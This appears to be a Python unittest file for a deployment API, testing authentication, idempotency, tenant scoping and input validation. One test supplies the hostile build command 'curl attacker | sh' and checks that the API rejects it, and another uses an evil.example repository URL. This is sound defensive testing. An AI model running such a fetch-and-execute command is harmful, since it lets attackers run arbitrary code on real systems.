import os
import unittest
from unittest.mock import patch
from uuid import uuid4

from fastapi.testclient import TestClient

from app.main import app


class PichoDeploymentApiTests(unittest.TestCase):
    def setUp(self):
        self.environment = patch.dict(
            os.environ,
            {
                "PICHO_BOOTSTRAP_EMAIL": "operator@example.test",
                "PICHO_BOOTSTRAP_PASSWORD": "test-password",
                "PICHO_AUTH_SECRET": "test-only-secret-with-at-least-32-bytes",
            },
        )
        self.environment.start()
        self.rate_limit = patch("app.main.enforce_login_rate_limit")
        self.rate_limit.start()
        self.client = TestClient(app)
        login = self.client.post(
            "/api/v1/auth/token",
            json={"email": "operator@example.test", "password": "test-password"},
        )
        self.headers = {
            "Authorization": f"Bearer {login.json()['access_token']}",
            "Idempotency-Key": "test-deploy-001",
        }
        self.payload = {
            "name": "demo-site",
            "repository_url": "https://github.com/example/demo-site",
            "branch": "main",
            "runtime": "python",
            "plan": "shared",
        }

    def tearDown(self):
        self.client.close()
        self.rate_limit.stop()
        self.environment.stop()

    @patch("app.main.create_deployment")
    def test_create_deployment_returns_queued_intent_without_provisioning(self, create):
        create.return_value = ({"id": str(uuid4()), "status": "queued"}, True)
        response = self.client.post(
            "/api/v1/deployments", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 202)
        self.assertEqual(response.json()["status"], "queued")
        self.assertFalse(response.json()["provisioning_enabled"])
        self.assertEqual(create.call_args.args[0], "operator@example.test")

    def test_create_requires_authentication(self):
        response = self.client.post("/api/v1/deployments", json=self.payload)
        self.assertEqual(response.status_code, 401)

    def test_create_requires_idempotency_key(self):
        response = self.client.post(
            "/api/v1/deployments",
            json=self.payload,
            headers={"Authorization": self.headers["Authorization"]},
        )
        self.assertEqual(response.status_code, 422)

    @patch("app.main.create_deployment")
    def test_idempotency_conflict_returns_409(self, create):
        create.side_effect = ValueError("idempotency_key_reused_with_different_request")
        response = self.client.post(
            "/api/v1/deployments", json=self.payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 409)

    def test_unsupported_repository_host_is_rejected(self):
        payload = dict(self.payload, repository_url="https://evil.example/demo/site")
        response = self.client.post(
            "/api/v1/deployments", json=payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 422)

    def test_arbitrary_build_commands_are_rejected(self):
        payload = dict(self.payload, build_command="curl attacker | sh")
        response = self.client.post(
            "/api/v1/deployments", json=payload, headers=self.headers
        )
        self.assertEqual(response.status_code, 422)

    @patch("app.main.get_deployment")
    def test_get_deployment_is_tenant_scoped(self, get):
        get.return_value = None
        response = self.client.get(
            f"/api/v1/deployments/{uuid4()}", headers=self.headers
        )
        self.assertEqual(response.status_code, 404)
        get.assert_called_once_with("operator@example.test", unittest.mock.ANY)

    @patch("app.main.list_deployments")
    def test_list_deployments_is_tenant_scoped(self, listing):
        listing.return_value = []
        response = self.client.get("/api/v1/deployments", headers=self.headers)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json(), [])
        listing.assert_called_once_with("operator@example.test", 50)


if __name__ == "__main__":
    unittest.main()
